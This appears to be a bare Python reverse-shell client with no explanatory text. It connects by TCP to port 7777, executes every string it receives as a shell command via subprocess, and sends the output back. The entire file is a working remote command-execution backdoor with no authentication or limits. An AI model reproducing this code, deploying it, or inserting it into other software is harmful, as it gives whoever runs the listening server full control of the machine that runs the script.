import socket
import threading
import subprocess
# Server setup
server_ip = socket.gethostbyname(socket.gethostname())
server_port = 7777
HEADER = 1024  # buffer size for recv
FORMAT = 'utf-8'

server_addr = (server_ip, server_port)
client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
client.connect(server_addr)

def recv():
	while True:
		cmd = client.recv(HEADER).decode(FORMAT)
		try:
			if cmd:
				output = subprocess.getoutput(cmd)
				client.send(output.encode(FORMAT))
		except:
			break

recv()

